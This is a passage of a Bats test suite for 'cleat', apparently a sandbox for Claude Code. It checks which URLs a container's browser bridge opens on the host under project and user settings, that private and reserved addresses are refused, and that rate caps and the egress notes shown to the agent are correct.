    exit "$_ac_rc"
  )
}

# resolve_caps of <project> off a terminal, as a session of the project.
_rb_resolve() {                          # <project>
  _is_interactive() { return 1; }
  _CFG_DONE=""
  resolve_caps "$1" < /dev/null > /dev/null 2>&1
}

# One cell of the table: what the watcher decides for <url> under the
# user's mode <mode>, with the project's state this process holds. Two
# digits: 1 when the bridge opens it, then 1 when the callback proxy starts.
# The same tests in the same order as _browser_watcher takes them.
_rb_cell() {                             # <url> <mode>
  local _BRIDGE_STATE _BRIDGE_HOSTS _BRIDGE_MODE d=0 a=0 o=0 x=0
  _bridge_take_project_state "$2"
  if _bridge_dest_allowed "$1"; then d=1; fi
  if _is_auth_url "$1"; then a=1; fi
  if [ "$a" = 1 ] && [ "$d" = 1 ] && _extract_callback_port "$1" > /dev/null 2>&1; then x=1; fi
  if _browser_should_open "$_BRIDGE_MODE" 0 "$a" "$d"; then o=1; fi
  printf '%s%s' "$o" "$x"
}

# The row of the table for the user's mode <mode>: the sign-in URL at each
# host of _RB_HOSTS, then the plain link at each.
_rb_row() {                              # <mode>
  local h out="s:"
  for h in $_RB_HOSTS; do
    out+=" $(_rb_cell "https://$h/oauth/authorize?client_id=x&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" "$1")"
  done
  out+=" p:"
  for h in $_RB_HOSTS; do
    out+=" $(_rb_cell "https://$h/page" "$1")"
  done
  printf '%s' "$out"
}

# The rows of the table every state shares: the default (safe), the user's
# own always (every page, a local one too, the proxy for the user's list)
# and off (nothing opens, the proxy for the user's list).
_RB_SAFE="s: 11 11 11 00 00 00 p: 00 00 00 00 00 00"
_RB_ALWAYS="s: 11 11 11 10 10 10 p: 10 10 10 10 10 10"
_RB_OFF="s: 01 01 01 00 00 00 p: 00 00 00 00 00 00"

# The rows of <project> after a person's yes and without it.
_rb_table() {                            # <project> <row with the record>
  local p="$1"
  printf '[browser]\norigin = user.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  # Without the record of a person's yes: an approval of the switch.
  approve_cleat "$p"
  _rb_resolve "$p"
  run _rb_row auto
  assert_output "$_RB_SAFE"
  # With it.
  _rb_person_yes "$p"
  _rb_resolve "$p"
  run _rb_row auto
  assert_output "$2"
  # The user's own mode decides over it.
  run _rb_row always
  assert_output "$_RB_ALWAYS"
  run _rb_row off
  assert_output "$_RB_OFF"
  # The copy holds it, the record of the yes is gone: safe.
  _cfg_dir "$p"
  rm -f "$_CFG_D/person"
  _CFG_HV_OF=""
  _rb_resolve "$p"
  run _rb_row auto
  assert_output "$_RB_SAFE"
  # The yes again, for what the caller reads after.
  _rb_person_yes "$p"
  _CFG_HV_OF=""
  _rb_resolve "$p"
}

@test "round B: the table of decisions, no section is the default" {
  _rb_project rbs '[caps]\ngit\n'
  _rb_table "$TEST_TEMP/rbs" "$_RB_SAFE"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "safe"
}

@test "round B: the table of decisions, allow = safe is the default" {
  _rb_project rbs2 '[caps]\ngit\n[browser]\nallow = safe\n'
  _rb_table "$TEST_TEMP/rbs2" "$_RB_SAFE"
}

@test "round B: the table of decisions, allow = yes opens every public page and never a local one" {
  _rb_project rby '[caps]\ngit\n[browser]\nallow = yes\n'
  _rb_table "$TEST_TEMP/rby" "s: 11 11 11 11 11 00 p: 10 10 10 10 10 00"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "yes"
}

@test "round B: the table of decisions, allow = no opens nothing and keeps the proxy of off" {
  _rb_project rbn '[caps]\ngit\n[browser]\nallow = no\n'
  _rb_table "$TEST_TEMP/rbn" "$_RB_OFF"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "no"
}

@test "round B: the table of decisions, a list replaces the built-in hosts and the user's own, Anthropic's own stay" {
  _rb_project rbl '[caps]\ngit\n[browser]\norigin = docs.example.com\n'
  _rb_table "$TEST_TEMP/rbl" "s: 00 11 00 11 00 00 p: 00 00 00 00 00 00"
  run printf '%s|%s' "$_CFG_BROWSER_STATE" "$_CFG_BROWSER_HOSTS"
  assert_output "list|docs.example.com"
  # Every one of Anthropic's own: the sign-in of Claude Code completes.
  local h
  for h in $_BROWSER_ORIGINS_ANTHROPIC; do
    run _rb_cell "https://$h/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto
    assert_output "11"
  done
  # CLEAT_BROWSER_ORIGINS of the shell does not count there either.
  CLEAT_BROWSER_ORIGINS="shell.example.com"
  run _rb_cell "https://shell.example.com/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto
  assert_output "00"
  # Under the user's own always it is his list again.
  run _rb_cell "https://shell.example.com/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" always
  assert_output "11"
  unset CLEAT_BROWSER_ORIGINS
}

@test "round B: a list wins over yes and safe, no wins over a list, an odd word reads as safe" {
  local rows
  _rb_project rbw1 '[browser]\nallow = yes\norigin = docs.example.com\n'
  _rb_project rbw2 '[browser]\nallow = safe\norigin = docs.example.com\n'
  _rb_project rbw3 '[browser]\nallow = no\norigin = docs.example.com\n'
  _rb_project rbw4 '[browser]\nallow = maybe\n'
  _rb_project rbw5 '[browser]\nallow = maybe\norigin = docs.example.com\n'
  _rb_project rbw6 '[browser]\nallow = YES\n'
  for rows in "rbw1 list" "rbw2 list" "rbw3 no" "rbw4 safe" "rbw5 list" "rbw6 yes"; do
    _rb_person_yes "$TEST_TEMP/${rows% *}"
    _rb_resolve "$TEST_TEMP/${rows% *}"
    run printf '%s %s' "${rows% *}" "$_CFG_BROWSER_STATE"
    assert_output "$rows"
  done
}

# Each of Anthropic's own is a host the built-in list holds, the hosts of
# Claude Code's own login.
@test "round B: Anthropic's own sign-in hosts are hosts of the built-in list" {
  local h
  for h in $_BROWSER_ORIGINS_ANTHROPIC; do
    case " $(printf '%s' "$_BROWSER_ORIGINS" | tr '\n' ' ') " in
      *" $h "*) ;;
      *) echo "$h is not on the built-in list"; return 1 ;;
    esac
  done
  run printf '%s' "$_BROWSER_ORIGINS_ANTHROPIC"
  assert_output "claude.ai claude.com platform.claude.com console.anthropic.com"
}

# The real watcher under each state: the variables resolve_caps set in
# this process reach it. Nothing else does.
@test "round B: the real watcher under a list opens a listed sign-in and Anthropic's own, refuses github.com" {
  _CFG_BROWSER_STATE=list
  _CFG_BROWSER_HOSTS="docs.example.com"
  _extract_callback_port() { echo "45454"; return 0; }
  _auth_callback_proxy() { : > "$TEST_TEMP/proxy.started"; [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  _bw_run_once "https://docs.example.com/oauth/authorize?client_id=x&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto 0 "mybox"
  run cat "$TEST_TEMP/opened.log"
  assert_output "https://docs.example.com/oauth/authorize?client_id=x&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb"
  run test -e "$TEST_TEMP/proxy.started"
  assert_success
  rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge" "$TEST_TEMP/opened.log" "$TEST_TEMP/proxy.started"
  _bw_run_once "https://claude.com/cai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto 0 "mybox"
  run test -s "$TEST_TEMP/opened.log"
  assert_success
  rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge" "$TEST_TEMP/opened.log" "$TEST_TEMP/proxy.started"
  _bw_run_once "https://github.com/login/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto 0 "mybox"
  run test -e "$TEST_TEMP/opened.log"
  assert_failure
  run test -e "$TEST_TEMP/proxy.started"
  assert_failure
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "BLOCKED-ORIGIN origin=github.com"
  # The report names the fix that works under the project's list.
  run _maybe_report_blocked_opens "$TEST_TEMP/bridge/proxy-log" 0
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Add it to [browser] of the project .cleat: origin = github.com"
  refute_output --partial "cleat browser allow"
}

@test "round B: the real watcher under yes opens a page at any public host and never a local one" {
  _CFG_BROWSER_STATE=yes
  _extract_callback_port() { echo "45454"; return 0; }
  _auth_callback_proxy() { : > "$TEST_TEMP/proxy.started"; [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  _bw_run_once "https://nowhere.example.com/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto 0 "mybox"
  run test -s "$TEST_TEMP/opened.log"
  assert_success
  run test -e "$TEST_TEMP/proxy.started"
  assert_success
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "opening URL on host (mode=any auth=1 dest=1)"
  rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge" "$TEST_TEMP/opened.log" "$TEST_TEMP/proxy.started"
  _bw_run_once "https://nowhere.example.com/page" auto 1 ""
  run test -s "$TEST_TEMP/opened.log"
  assert_success
  rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge" "$TEST_TEMP/opened.log"
  _bw_run_once "http://192.168.1.4/page" auto 1 ""
  run test -e "$TEST_TEMP/opened.log"
  assert_failure
  rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge" "$TEST_TEMP/opened.log"
  _bw_run_once "http://localhost:8080/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto 0 "mybox"
  run test -e "$TEST_TEMP/opened.log"
  assert_failure
  run test -e "$TEST_TEMP/proxy.started"
  assert_failure
}

@test "round B: the real watcher under no opens nothing and runs the proxy as off does" {
  _CFG_BROWSER_STATE=no
  _extract_callback_port() { echo "45454"; return 0; }
  _auth_callback_proxy() { : > "$TEST_TEMP/proxy.started"; [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  _bw_run_once "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto 0 "mybox"
  run test -e "$TEST_TEMP/opened.log"
  assert_failure
  run test -e "$TEST_TEMP/proxy.started"
  assert_success
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "deferring URL to terminal (mode=off"
  refute_output --partial "BLOCKED-ORIGIN"
}

# The user's own mode wins: his off is not overruled by a project's yes,
# his always not narrowed by a project's list.
@test "round B: the real watcher under the user's own off opens nothing for a project's yes" {
  _CFG_BROWSER_STATE=yes
  _bw_run_once "https://nowhere.example.com/page" off 1 ""
  run test -e "$TEST_TEMP/opened.log"
  assert_failure
  rm -rf "$TEST_TEMP/clip" "$TEST_TEMP/bridge"
  _CFG_BROWSER_STATE=list
  _CFG_BROWSER_HOSTS="docs.example.com"
  _bw_run_once "https://github.com/page" always 1 ""
  run test -s "$TEST_TEMP/opened.log"
  assert_success
}

# Two cleat processes of two projects at once: each watcher takes the state
# of its own process. Nothing is exported, so a child sees none of it.
@test "round B: two projects at once keep their own state, no child sees it" {
  local pa="$TEST_TEMP/rba" pb="$TEST_TEMP/rbb" da="$TEST_TEMP/ca/clip" db="$TEST_TEMP/cb/clip" wa wb i
  _rb_project rba '[browser]\nallow = yes\n'
  _rb_project rbb '[caps]\ngit\n'
  _rb_person_yes "$pa"
  _rb_person_yes "$pb"
  mkdir -p "$da" "$db"
  _bw_fake_open
  cp "$TEST_TEMP/fake_open" "$TEST_TEMP/open_a"
  sed "s#opened.log#opened_b.log#" "$TEST_TEMP/fake_open" > "$TEST_TEMP/open_b"
  chmod +x "$TEST_TEMP/open_b"
  ( _rb_resolve "$pa"; _browser_watcher "$da" "$TEST_TEMP/open_a" "" auto 1 ) > /dev/null 2>&1 &
  wa=$!
  ( _rb_resolve "$pb"; _browser_watcher "$db" "$TEST_TEMP/open_b" "" auto 1 ) > /dev/null 2>&1 &
  wb=$!
  for i in $(seq 1 50); do
    if test -d "$TEST_TEMP/ca/bridge" && test -d "$TEST_TEMP/cb/bridge"; then break; fi
    sleep 0.2
  done
  printf 'https://nowhere.example.com/page' > "$da/.browser-open"
  printf 'https://nowhere.example.com/page' > "$db/.browser-open"
  for i in $(seq 1 50); do
    if grep -q "opening URL\|deferring URL" "$TEST_TEMP/ca/bridge/proxy-log" 2>/dev/null \
      && grep -q "opening URL\|deferring URL" "$TEST_TEMP/cb/bridge/proxy-log" 2>/dev/null; then break; fi
    sleep 0.2
  done
  kill "$wa" "$wb" 2>/dev/null || true
  wait "$wa" "$wb" 2>/dev/null || true
  run cat "$TEST_TEMP/opened.log"
  assert_output "https://nowhere.example.com/page"
  run test -e "$TEST_TEMP/opened_b.log"
  assert_failure
  # One process that resolves one project and then another keeps none of
  # the first: a box of the second gets its own state.
  _rb_resolve "$pa"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "yes"
  _rb_resolve "$pb"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "safe"
  # The state of this process reaches no child.
  _rb_resolve "$pa"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "yes"
  run bash -c 'printf "%s|%s" "${_CFG_BROWSER_STATE-unset}" "${_CFG_BROWSER_HOSTS-unset}"'
  assert_output "unset|unset"
  # A count only: the environment of a test is never printed.
  run bash -c 'env | grep -c "^_CFG_BROWSER\|^_BRIDGE_" || true'
  assert_output "0"
}

# Nothing of a project's section is written to the user's own config: its
# bytes are the same before and after a person's yes, a launch and a URL.
@test "round B: the global config is the same byte for byte under a project's section" {
  local p="$TEST_TEMP/rbg"
  printf '[caps]\ngit\n[browser]\norigin = user.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  cp "$CLEAT_GLOBAL_CONFIG" "$TEST_TEMP/global.before"
  _rb_project rbg '[browser]\norigin = docs.example.com\n'
  _rb_person_yes "$p"
  _rb_resolve "$p"
  _bw_run_once "https://docs.example.com/page" auto 1 ""
  run cmp "$CLEAT_GLOBAL_CONFIG" "$TEST_TEMP/global.before"
  assert_success
  run _bridge_origin_persisted docs.example.com
  assert_failure
}

# The caps of the bridge are counted as before under yes: six opens a
# minute a box, the seventh is held and logged.
@test "round B: the caps of the bridge hold under allow = yes" {
  _CFG_BROWSER_STATE=yes
  local dir="$TEST_TEMP/clip" wpid i j seen
  mkdir -p "$dir"
  _bw_fake_open
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" "auto" "0" >/dev/null 2>&1 &
  wpid=$!
  for i in $(seq 1 50); do
    if test -d "$TEST_TEMP/bridge"; then break; fi
    sleep 0.1
  done
  for i in 1 2 3 4 5 6 7; do
    printf 'https://x.example/rate/%s' "$i" > "$dir/.browser-open"
    for j in 1 2 3 4 5 6 7 8 9 10; do
      seen="$(grep -c "opening URL\|$_BROWSER_CAPPED_MARK" "$TEST_TEMP/bridge/proxy-log" 2>/dev/null || true)"
      [ "${seen:-0}" -ge "$i" ] && break
      sleep 0.3
    done
  done
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  run awk 'END { print NR }' "$TEST_TEMP/opened.log"
  assert_output "6"
  run grep -c "$_BROWSER_CAPPED_MARK" "$TEST_TEMP/bridge/proxy-log"
  assert_output "1"
}

# ── Round T of v1.7.1: under allow = yes a box reaches public space only ────
# A project's allow = yes opens every page whose host the local test lets
# through, without a click. So that test refuses every IPv4 space that is
# not public: this network, the shared space of a mesh network, the
# protocol assignments, the benchmark space, multicast, the reserved space
# and the broadcast address. Each range is held at both of its edges and by
# the public address just outside each edge.

_RT_LOCAL="0.0.0.0 0.0.0.1 0.1.2.3 0.255.255.255 100.64.0.0 100.64.0.1 100.100.100.100 100.127.255.255 192.0.0.0 192.0.0.255 198.18.0.0 198.19.249.1 198.19.255.255 224.0.0.0 224.0.0.1 239.255.255.255 240.0.0.0 255.255.255.254 255.255.255.255"
_RT_PUBLIC="1.0.0.0 100.63.255.255 100.128.0.0 191.255.255.255 192.0.1.0 198.17.255.255 198.20.0.0 223.255.255.255"
# Round U of v1.7.1: one address in every arm of a range written in several
# arms (100.64.0.0/10 in four, 224.0.0.0/3 in four, 172.16.0.0/12 in three)
# and the documentation networks at both edges, each with the public
# address beside it on both sides.
_RT_LOCAL+=" 100.69.255.255 100.70.0.1 100.99.255.255 100.110.0.1 100.119.255.255 100.120.0.1"
_RT_LOCAL+=" 229.255.255.255 230.0.0.1 245.0.0.1 249.255.255.255 250.0.0.1"
_RT_LOCAL+=" 172.16.0.1 172.19.255.255 172.20.0.1 172.29.255.255 172.30.0.1 172.31.255.255"
_RT_LOCAL+=" 192.0.2.0 192.0.2.255 198.51.100.0 198.51.100.255 203.0.113.0 203.0.113.255"
_RT_PUBLIC+=" 172.15.255.255 172.32.0.0 192.0.1.255 192.0.3.0 198.51.99.255 198.51.101.0"
_RT_PUBLIC+=" 203.0.112.255 203.0.114.0"

@test "round T: every IPv4 space that is not public is local, the public address beside each edge is not" {
  local h
  for h in $_RT_LOCAL; do
    run _bridge_host_is_local "$h"
    assert_success
  done
  for h in $_RT_PUBLIC; do
    run _bridge_host_is_local "$h"
    assert_failure
  done
}

@test "round T: under a project's allow = yes no address that is not public opens, the public ones beside them do" {
  _rb_project rty '[caps]\ngit\n[browser]\nallow = yes\n'
  _rb_person_yes "$TEST_TEMP/rty"
  _rb_resolve "$TEST_TEMP/rty"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "yes"
  local h
  for h in $_RT_LOCAL; do
    run _rb_cell "http://$h/page" auto
    assert_output "00"
    run _rb_cell "https://$h/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto
    assert_output "00"
  done
  for h in $_RT_PUBLIC; do
    run _rb_cell "http://$h/page" auto
    assert_output "10"
  done
  # An IPv6 literal in brackets is no host to the parser of a URL, in every
  # form: loopback, mapped IPv4, unique local, link local, multicast, the
  # unspecified address and a NAT64 prefix over a private IPv4.
  for h in '[::1]' '[::ffff:127.0.0.1]' '[::ffff:10.0.0.1]' '[fd00::1]' '[fe80::1]' \
           '[ff02::1]' '[::]' '[64:ff9b::c0a8:101]' '[64:ff9b::10.0.0.1]' '[2606:4700::1111]'; do
    run _rb_cell "http://$h/page" auto
    assert_output "00"
    run _rb_cell "http://$h:8080/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto
    assert_output "00"
  done
}

@test "round T: a project's list that names an address that is not public drops it as a local host" {
  local h
  for h in $_RT_LOCAL; do
    _cfg_browser_of "origin = $h"$'\n'"origin = docs.example.com"
    run printf '%s|%s' "$_CFG_BR_STATE" "$_CFG_HOSTS_OK"
    assert_output "list|docs.example.com"
  done
  for h in $_RT_PUBLIC; do
    _cfg_browser_of "origin = $h"
    run printf '%s|%s' "$_CFG_BR_STATE" "$_CFG_HOSTS_OK"
    assert_output "list|$h"
  done
}

@test "round T: cleat browser allow refuses an address that is not public with the words of a local host" {
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  local h
  for h in $_RT_LOCAL; do
    run cmd_browser allow "$h"
    assert_failure
    assert_output --partial "is a loopback or private address"
  done
  run test -e "$CLEAT_GLOBAL_CONFIG"
  assert_failure
  run cmd_browser allow 100.128.0.0
  assert_success
  run cat "$CLEAT_GLOBAL_CONFIG"
  assert_output --partial "origin = 100.128.0.0"
}

# The empty list at the step where the watcher takes it: a list whose
# every host was dropped is still a list there, of Anthropic's own alone.
# Taken only where a host is kept, it ran as safe at the bridge while every
# row said Anthropic's sign-in hosts.
@test "round T: the watcher takes a list with no host as a list of Anthropic's own" {
  local _BRIDGE_STATE _BRIDGE_HOSTS _BRIDGE_MODE
  _CFG_BROWSER_STATE=list
  _CFG_BROWSER_HOSTS=""
  _bridge_take_project_state auto
  run _bridge_origin_allowed github.com
  assert_failure
  run _bridge_origin_allowed claude.ai
  assert_success
}

# cleat egress status and the egress fragment Claude reads in a caged box
# say the state of [browser] in force for the project's boxes, one line a
# state (T2 of round T). The default, a copy without the record of a
# person's yes and the user's own always and off say what they said
# before, byte for byte.
_rt_plain() { sed $'s/\033\\[[0-9;]*m//g' <<< "$1"; }
_rt_status() { _egress_status_channels 2>&1; }
_rt_frag() { _egress_fragment_claude_md strict "a.example.com" 2>&1 | tr '\n' ' ' | tr -s ' '; }
# The state of <project> approved by a person, read by each place from the
# store as a status run (by the folder it stands in) and a launch (by the
# project it resolved) find it.
_rt_in() {                               # <project>
  _rt_p="$1"
  _cleat_caller_dir() { printf '%s' "$_rt_p"; }
}

@test "round T: cleat egress status says the state of a project's [browser] in force" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  _RESOLVED_PROJECT=""
  local base
  _rb_project rtnone '[caps]\ngit\n'
  _rt_in "$TEST_TEMP/rtnone"
  base="$(_rt_status)"
  run _rt_plain "$base"
  assert_line --partial "<= 30 per session, <= 2048 bytes, "
  refute_output --partial "from .cleat"
  _rb_project rtsy '[caps]\ngit\n[browser]\nallow = yes\n'
  _rb_person_yes "$TEST_TEMP/rtsy"
  _rt_in "$TEST_TEMP/rtsy"
  run _rt_status
  assert_line "$(printf '%b' "                        ${AMBER}any page at a public origin, from .cleat${RESET}")"
  run _rt_plain "$output"
  assert_line "    !  browser   auto   a URL the box writes opens in your host browser"
  assert_line "                        <= 30 per session, <= 2048 bytes"
  refute_output --partial "listed origins"
  # The user's own mode over it: as before.
  CLEAT_BROWSER_BRIDGE=always run _rt_status
  run _rt_plain "$output"
  assert_line "    !  browser   always  ANY origin the box picks, destination check off"
  CLEAT_BROWSER_BRIDGE=off run _rt_status
  run _rt_plain "$output"
  assert_line "       browser   off    nothing the box writes opens on the host"
  # The copy without the record of the yes: byte for byte the default.
  _cfg_dir "$TEST_TEMP/rtsy"
  rm -f "$_CFG_D/person"
  _CFG_HV_OF=""
  run _rt_status
  assert_output "$base"
  _rb_project rtsn '[caps]\ngit\n[browser]\nallow = no\n'
  _rb_person_yes "$TEST_TEMP/rtsn"
  _rt_in "$TEST_TEMP/rtsn"
  run _rt_status
  run _rt_plain "$output"
  assert_line "       browser   auto   nothing is opened, from .cleat"
  refute_output --partial "a URL the box writes opens"
  _rb_project rtsl '[caps]\ngit\n[browser]\norigin = docs.example.com\norigin = sso.example.com\n'
  _rb_person_yes "$TEST_TEMP/rtsl"
  _rt_in "$TEST_TEMP/rtsl"
  run _rt_status
  run _rt_plain "$output"
  assert_line "                        2 hosts of .cleat and Anthropic's sign-in hosts"
  refute_output --partial "listed origins"
  _rb_project rtsl1 '[caps]\ngit\n[browser]\norigin = docs.example.com\n'
  _rb_person_yes "$TEST_TEMP/rtsl1"
  _rt_in "$TEST_TEMP/rtsl1"
  run _rt_status
  run _rt_plain "$output"
  assert_line "                        1 host of .cleat and Anthropic's sign-in hosts"
  _rb_project rtsl0 '[caps]\ngit\n[browser]\nallow = only\n'
  _rb_person_yes "$TEST_TEMP/rtsl0"
  _rt_in "$TEST_TEMP/rtsl0"
  run _rt_status
  run _rt_plain "$output"
  assert_line "                        only Anthropic's sign-in hosts, from .cleat"
}

@test "round T: the egress fragment says the state of a project's [browser] in force" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  local base
  _rb_project rtfnone '[caps]\ngit\n'
  _RESOLVED_PROJECT="$TEST_TEMP/rtfnone"
  base="$(_rt_frag)"
  run printf '%s' "$base"
  assert_output --partial 'a small fixed set of origins, and that is not covered by the list above.'
  _rb_project rtfy '[caps]\ngit\n[browser]\nallow = yes\n'
  _rb_person_yes "$TEST_TEMP/rtfy"
  _RESOLVED_PROJECT="$TEST_TEMP/rtfy"
  run _rt_frag
  assert_output --partial "Your host's browser can be asked to open any page at a public origin that this box writes (allow = yes in the project's .cleat). That way is not covered by the list above."
  refute_output --partial "small fixed set"
  refute_output --partial $'\033'
  # The user's own mode over it: as before.
  CLEAT_BROWSER_BRIDGE=always run _rt_frag
  assert_output --partial "open any URL this box writes (CLEAT_BROWSER_BRIDGE=always on the host)"
  CLEAT_BROWSER_BRIDGE=off run _rt_frag
  assert_output --partial "Nothing this box writes opens in your host's browser. "
  refute_output --partial "allow = "
  # The copy without the record of the yes: byte for byte the default.
  _cfg_dir "$TEST_TEMP/rtfy"
  rm -f "$_CFG_D/person"
  _CFG_HV_OF=""
  run _rt_frag
  assert_output "$base"
  _rb_project rtfn '[caps]\ngit\n[browser]\nallow = no\n'
  _rb_person_yes "$TEST_TEMP/rtfn"
  _RESOLVED_PROJECT="$TEST_TEMP/rtfn"
  run _rt_frag
  assert_output --partial "Nothing this box writes opens in your host's browser (allow = no in the project's .cleat)."
  refute_output --partial "small fixed set"
  _rb_project rtfl '[caps]\ngit\n[browser]\norigin = docs.example.com\norigin = sso.example.com\n'
  _rb_person_yes "$TEST_TEMP/rtfl"
  _RESOLVED_PROJECT="$TEST_TEMP/rtfl"
  run _rt_frag
  assert_output --partial "open a URL at Anthropic's sign-in hosts and at 2 hosts listed in the project's .cleat. That way is not covered by the list above. \`cleat browser origins\` on the host shows the set."
  _rb_project rtfl1 '[caps]\ngit\n[browser]\norigin = docs.example.com\n'
  _rb_person_yes "$TEST_TEMP/rtfl1"
  _RESOLVED_PROJECT="$TEST_TEMP/rtfl1"
  run _rt_frag
  assert_output --partial "open a URL at Anthropic's sign-in hosts and at 1 host listed in the project's .cleat. That way is not covered by the list above."
  _rb_project rtfl0 '[caps]\ngit\n[browser]\nallow = only\n'
  _rb_person_yes "$TEST_TEMP/rtfl0"
  _RESOLVED_PROJECT="$TEST_TEMP/rtfl0"
  run _rt_frag
  assert_output --partial "open a URL at Anthropic's sign-in hosts alone (a list in the project's .cleat). That way is not covered by the list above."
  # Under an open policy the same states name the proxy.
  _RESOLVED_PROJECT="$TEST_TEMP/rtfl"
  run _egress_fragment_claude_md open ""
  run tr '\n' ' ' <<< "$output"
  assert_output --partial "listed in the project's .cleat. That way does not go through this proxy."
  _RESOLVED_PROJECT=""
}

# A write of the machine's policy run in one project rewrites the note of a
# running caged box of another (fix 1 of round T): the note says the state
# of the box's own project, a named box and a fork box alike.
@test "round T: a global egress write says each box's own project in its note" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  local cq cqw cqf cp note
  _rb_project rtgp '[caps]\ngit\n'
  _rb_project rtgq '[caps]\ngit\n[browser]\nallow = yes\n'
  _rb_person_yes "$TEST_TEMP/rtgq"
  cq="$(container_name_for "$TEST_TEMP/rtgq")"
  cqw="$(container_name_for "$TEST_TEMP/rtgq" web)"
  cp="$(container_name_for "$TEST_TEMP/rtgp")"
  # A fork box of Q (round U): a named box of Q with the fork marker, its
  # workspace a copy that has no store of its own.
  cqf="$(container_name_for "$TEST_TEMP/rtgq" fk)"
  _fork_mark "$cqf"
  _RT_BOXES="$cq"$'\n'"$cqw"$'\n'"$cp"$'\n'"$cqf"
  # Only the engine is stood in for. Q has a named box beside its first.
  _EGRESS_ENFORCING=1
  _daemon_up() { return 0; }
  _run_bounded() { shift; if [ "$1" = docker ] && [ "$2" = ps ]; then printf '%s\n' "$_RT_BOXES"; return 0; fi; "$@"; }
  _egress_gateway_policy_here() { return 0; }
  is_running() { return 0; }
  container_exists() { return 0; }
  _container_has_kit_mounts() { return 0; }
  _egress_label_read() { _EG_LABEL_SET=1; return 0; }
  _egress_resolve() { _EG_MODE=strict; _EG_HOSTS=a.example.com; _EG_PIN_BROKEN=0; return 0; }
  _egress_push_containable() { return 0; }
  _egress_rendered_read() { _EGR_MODE=strict; _EGR_HOSTS=a.example.com; }
  _egress_render_policy() { return 0; }
  _egress_reload() { echo D; }
  _egress_live_digest() { echo D; }
  _egress_policy_digest() { echo D; }
  # The process of the write stands in project P.
  _RESOLVED_PROJECT="$TEST_TEMP/rtgp"
  run _egress_apply_now ""
  assert_success
  assert_output --partial "Applied to ${cq}"
  note="$(tr '\n' ' ' < "$CLEAT_RUN_DIR/$cq/kit/CLAUDE.md")"
  run printf '%s' "$note"
  assert_output --partial "open any page at a public origin that this box writes (allow = yes in the project's .cleat)"
  refute_output --partial "small fixed set"
  note="$(tr '\n' ' ' < "$CLEAT_RUN_DIR/$cqw/kit/CLAUDE.md")"
  run printf '%s' "$note"
  assert_output --partial "open any page at a public origin that this box writes (allow = yes in the project's .cleat)"
  run _box_is_fork "$cqf"
  assert_success
  note="$(tr '\n' ' ' < "$CLEAT_RUN_DIR/$cqf/kit/CLAUDE.md")"
  run printf '%s' "$note"
  assert_output --partial "open any page at a public origin that this box writes (allow = yes in the project's .cleat)"
  # A box of P, which has no approved copy, keeps the default.
  note="$(tr '\n' ' ' < "$CLEAT_RUN_DIR/$cp/kit/CLAUDE.md")"
  run printf '%s' "$note"
  assert_output --partial "a small fixed set of origins"
  refute_output --partial "allow = yes"
  # The same write run in Q says P's default in P's box.
  _RESOLVED_PROJECT="$TEST_TEMP/rtgq"
  _CFG_HV_OF=""
  run _egress_apply_now ""
  assert_success
  note="$(tr '\n' ' ' < "$CLEAT_RUN_DIR/$cp/kit/CLAUDE.md")"
  run printf '%s' "$note"
  assert_output --partial "a small fixed set of origins"
  _RESOLVED_PROJECT=""
}

# ── Round U of v1.7.1: the ranges of round T judge a written address ───────
# The arms round T added matched the first labels of a NAME too, so
# 224.example.com, public in the release, was refused as a local host. They
# judge a host whose last label is a number now. Each name below is public
# under a project's allow = yes, at cleat browser allow and in a project's
# list. The same number written as a dotted quad is refused in each.
_RU_PAIRS="0.example.com|0.0.0.1 0.pool.example.org|0.1.2.3 100.64.example.com|100.64.0.1
100.70.example.com|100.70.0.1 192.0.0.example.com|192.0.0.1 198.18.example.com|198.18.0.1
198.19.cdn.example.net|198.19.0.1 224.example.com|224.0.0.1 239.example.com|239.0.0.1
250.example.com|250.0.0.1 255.example.com|255.255.255.255 100.99.example.com|100.99.0.1
